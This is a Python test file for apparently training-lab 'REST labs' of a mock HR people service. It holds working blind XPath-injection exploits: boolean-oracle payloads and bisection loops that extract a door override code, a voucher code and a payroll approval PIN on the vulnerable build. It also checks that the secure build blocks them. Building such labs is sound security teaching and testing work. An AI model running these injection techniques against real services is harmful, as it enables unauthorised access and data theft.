"""The Very Hard and Insane REST labs of the people service (PLAN §14): each whole exploit or chain works on the
vulnerable build, every injection step is blocked on the secure build, and the legitimate requests give the same
results in both builds."""
from __future__ import annotations

import json

from conftest import JORDAN, NINA, SEEDS


def body(reply: dict) -> dict:
    assert reply["ok"] is True, reply
    text = reply["result"]["body"]
    return json.loads(text) if text else {}


def status(reply: dict) -> int:
    return reply["result"]["status"]


def bisect(alphabet: str, below) -> str:
    """The character of ``alphabet`` picked out by the oracle ``below(chars)`` ("the character is one of chars")."""
    chars = alphabet
    while len(chars) > 1:
        half = chars[:len(chars) // 2]
        chars = half if below(half) else chars[len(chars) // 2:]
    return chars


# ------------------------------------------------------------------------------ REST-VH-01 badge sync
CODE_ALPHABET = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
OVERRIDE = "//door[@id='MAN-SR-1']/@override-code"


def badge(svc, zone: str | None, site: str = "MAN", number: str = "B-71104") -> dict:
    params = {"site": site, "badge": number}
    if zone is not None:
        params["zone"] = zone
    return svc.op("rest.badge_check", JORDAN, **params)


def door_bit(svc, condition: str) -> bool:
    return status(badge(svc, f"x' or ({condition}) or 'a'='b")) == 204


def test_badge_check_parity(svc, mode):
    svc.prepare("rest-vh-badge-sync-oracle", mode)
    assert status(badge(svc, None)) == 204
    assert status(badge(svc, "GEN")) == 204 and badge(svc, "GEN")["result"]["body"] == ""
    assert status(badge(svc, "SR")) == 404
    assert status(badge(svc, "GEN", number="B-99999")) == 404
    assert status(badge(svc, "GEN", site="LDN-CW")) == 404
    assert status(badge(svc, "GEN", site="PAR")) == 404
    assert status(badge(svc, "GEN", number="71104")) == 400
    doors = body(svc.op("rest.facility_doors", JORDAN, site="MAN"))["doors"]
    assert [d["id"] for d in doors] == ["MAN-ENT-1", "MAN-SR-1", "MAN-SEC-1"]
    assert "override" not in json.dumps(doors)
    wrong = svc.op("rest.door_override", JORDAN, door="MAN-SR-1", body='{"code": "AAAAAAAA"}')
    assert status(wrong) == 403 and wrong["meta"]["event"] is None


def test_badge_oracle_exploit_vulnerable(svc):
    svc.prepare("rest-vh-badge-sync-oracle", "vulnerable")
    assert door_bit(svc, "1=1") and not door_bit(svc, "1=2")
    assert status(badge(svc, "x' or (")) == 404                 # a broken filter is "no access" too
    length = next(n for n in range(1, 20) if door_bit(svc, f"string-length({OVERRIDE})={n}"))
    code = "".join(bisect(CODE_ALPHABET, lambda chars, i=i: door_bit(
        svc, f"contains('{chars}',substring({OVERRIDE},{i},1))")) for i in range(1, length + 1))
    assert code == SEEDS["rest-vh-badge-sync-oracle"]["override_code"]
    reply = svc.op("rest.door_override", JORDAN, door="MAN-SR-1", body=json.dumps({"code": code}))
    assert status(reply) == 200 and body(reply)["status"] == "released"
    assert reply["meta"]["event"] == {"type": "archive.unlocked", "object": "MAN-SR-1"}


def test_badge_oracle_blocked_secure(svc):
    svc.prepare("rest-vh-badge-sync-oracle", "secure")
    for condition in ("1=1", "1=2", f"string-length({OVERRIDE})=8"):
        reply = badge(svc, f"x' or ({condition}) or 'a'='b")
        assert status(reply) == 400 and reply["meta"]["selected"] == []
    assert "$zone" in badge(svc, "GEN")["meta"]["expression"]


# ------------------------------------------------------------------------------ REST-VH-04 skills matrix
VOUCHER = "//voucher[5]/@code"


def matrix(svc, skill: str = "ITIL 4", min_level: str = "1") -> dict:
    return svc.op("rest.skills_matrix", JORDAN, skill=skill, min_level=min_level)


def skills_bit(svc, condition: str) -> bool:
    payload = f"9 or {condition}"
    assert len(payload) <= 100 and "'" not in payload and '"' not in payload
    return body(matrix(svc, min_level=payload))["employees"] > 0


def test_skills_matrix_parity(svc, mode):
    svc.prepare("rest-vh-skills-matrix-no-quotes", mode)
    counts = [body(matrix(svc, min_level=level))["employees"] for level in "123"]
    assert counts[0] >= counts[1] >= counts[2] > 0
    assert body(matrix(svc, skill="Basket weaving"))["employees"] == 0
    assert status(matrix(svc, skill="ITIL 4' or '1'='1")) == 400          # the input rule holds in both builds
    assert status(matrix(svc, skill="x" * 101)) == 400
    listing = body(svc.op("rest.learning_vouchers", JORDAN))
    assert [v["id"] for v in listing["vouchers"]][-1] == "LV-2026-044"
    assert listing["vouchers"][-1]["status"] == "available"
    assert listing["code_format"] == {"length": 8, "charset": CODE_ALPHABET}
    assert "code" not in json.dumps(listing["vouchers"])
    wrong = svc.op("rest.voucher_redeem", JORDAN, id="LV-2026-044", body='{"code": "AAAAAAAA"}')
    assert status(wrong) == 403 and wrong["meta"]["event"] is None
    used = svc.op("rest.voucher_redeem", JORDAN, id="LV-2026-031", body='{"code": "AAAAAAAA"}')
    assert status(used) == 409


def test_skills_matrix_exploit_vulnerable(svc):
    svc.prepare("rest-vh-skills-matrix-no-quotes", "vulnerable")
    assert skills_bit(svc, "1=1") and not skills_bit(svc, "1=2")
    charset = body(svc.op("rest.learning_vouchers", JORDAN))["code_format"]["charset"]
    assert skills_bit(svc, f"string-length({VOUCHER})=8")
    code = ""
    for i in range(1, 9):
        position = f"string-length(substring-before(//charset,substring({VOUCHER},{i},1)))"
        lo, hi = 0, len(charset) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if skills_bit(svc, f"{position}<={mid}"):
                hi = mid
            else:
                lo = mid + 1
        code += charset[lo]
    assert code == SEEDS["rest-vh-skills-matrix-no-quotes"]["voucher_code"]
    reply = svc.op("rest.voucher_redeem", JORDAN, id="LV-2026-044", body=json.dumps({"code": code}))
    assert status(reply) == 200 and body(reply)["status"] == "activated"
    assert reply["meta"]["event"] == {"type": "account.activated", "object": "LV-2026-044"}


def test_skills_matrix_blocked_secure(svc):
    svc.prepare("rest-vh-skills-matrix-no-quotes", "secure")
    for condition in ("1=1", "1=2", f"string-length({VOUCHER})=8"):
        assert status(matrix(svc, min_level=f"9 or {condition}")) == 400
    reply = matrix(svc, min_level="2")
    assert "$skill" in reply["meta"]["expression"] and "$min" in reply["meta"]["expression"]


# ------------------------------------------------------------------------------ REST-INS-04 payroll export batch
QUEUED = "/directory/payroll/batch[@status='queued']"


def export(svc, actor: dict, fields: str | None = None) -> dict:
    return svc.op("rest.team_export", actor, **({"fields": fields} if fields is not None else {}))


def export_status(svc, batch: str, approver: str) -> dict:
    return svc.op("rest.export_status", NINA, batch=batch, approver=approver)


def test_team_exports_parity(svc, mode):
    svc.prepare("rest-ins-payroll-export-batch", mode)
    out = body(export(svc, NINA))
    assert out["manager"] == "E1077" and out["columns"] == ["id", "name", "title", "email", "extension"]
    assert out["count"] == 8 and {r["id"] for r in out["rows"]} >= {"E1104", "E1028"}
    jordan = next(r for r in out["rows"] if r["id"] == "E1104")
    assert jordan["name"] == "Jordan Reyes" and jordan["email"] == "jordan.reyes@nexacorp.example"
    custom = body(export(svc, NINA, "name,contact/phone,employment/grade"))
    assert all(r["contact/phone"].startswith("+") and r["employment/grade"] for r in custom["rows"])
    assert status(export(svc, JORDAN)) == 403
    assert status(svc.op("rest.export_status", JORDAN, batch="PB-2026-11-C4T", approver="E1003")) == 403
    assert body(export_status(svc, "PB-2026-11-C4T", "E1003"))["status"] == "ready"
    assert body(export_status(svc, "PB-2026-11-C4T", "E1001"))["status"] == "pending"
    assert status(export_status(svc, "PB-2026-99-ZZZ", "E1003")) == 404
    assert status(export_status(svc, "PB-26", "E1003")) == 400
    released = svc.op("rest.export_release", NINA, batch="PB-2026-11-C4T", body='{"approver": "E1003", "pin": "1"}')
    assert status(released) == 409
    batch = body(export(svc, NINA, f"{QUEUED}/@id"))["rows"][0][f"{QUEUED}/@id"] if mode == "vulnerable" \
        else "PB-2026-12-JT6"
    wrong = svc.op("rest.export_release", NINA, batch=batch, body='{"approver": "E1003", "pin": "00000000"}')
    assert status(wrong) == 403 and SEEDS["rest-ins-payroll-export-batch"]["download_key"] not in json.dumps(wrong)


def test_payroll_chain_vulnerable(svc):
    svc.prepare("rest-ins-payroll-export-batch", "vulnerable")
    seed = SEEDS["rest-ins-payroll-export-batch"]
    # Step 2: the export's custom columns are read as paths, so the queued batch and its approver come out.
    rows = body(export(svc, NINA, f"name,{QUEUED}/@id,{QUEUED}/@approver"))["rows"]
    batch, approver = rows[0][f"{QUEUED}/@id"], rows[0][f"{QUEUED}/@approver"]
    assert (batch, approver) == ("PB-2026-12-JT6", "E1003")
    # The export's copy holds neither the approvals nor the vault.
    leak = body(export(svc, NINA, "count(//approval),count(//key),string(//@pin)"))["rows"][0]
    assert leak == {"id": leak["id"], "count(//approval)": "0", "count(//key)": "0", "string(//@pin)": ""}

    # Step 3: the status check's approver is a blind oracle on the approval, which holds the PIN.
    def bit(condition: str) -> bool:
        return body(export_status(svc, batch, f"{approver}' and {condition} and '1'='1"))["status"] == "ready"

    assert bit("1=1") and not bit("1=2")
    assert not bit("count(//key)>0")                                       # no vault in the status copy
    length = next(n for n in range(1, 13) if bit(f"string-length(@pin)={n}"))
    pin = "".join(bisect("0123456789", lambda digits, i=i: bit(f"contains('{digits}',substring(@pin,{i},1))"))
                  for i in range(1, length + 1))
    assert pin == seed["approval_pin"]
    # Step 4: the release returns the download key.
    reply = svc.op("rest.export_release", NINA, batch=batch, body=json.dumps({"approver": approver, "pin": pin}))
    assert status(reply) == 200 and body(reply)["download"]["key"] == seed["download_key"]


def test_payroll_chain_blocked_secure(svc):
    svc.prepare("rest-ins-payroll-export-batch", "secure")
    for fields in (f"name,{QUEUED}/@id", "/directory/payroll/batch/@id", "count(//approval)"):
        reply = export(svc, NINA, fields)
        assert status(reply) == 400 and "PB-2026-12-JT6" not in reply["result"]["body"]
    for condition in ("1=1", "1=2", "string-length(@pin)=8"):
        reply = export_status(svc, "PB-2026-12-JT6", f"E1003' and {condition} and '1'='1")
        assert status(reply) == 400 and "ready" not in reply["result"]["body"]
    assert "$approver" in export_status(svc, "PB-2026-12-JT6", "E1003")["meta"]["expression"]
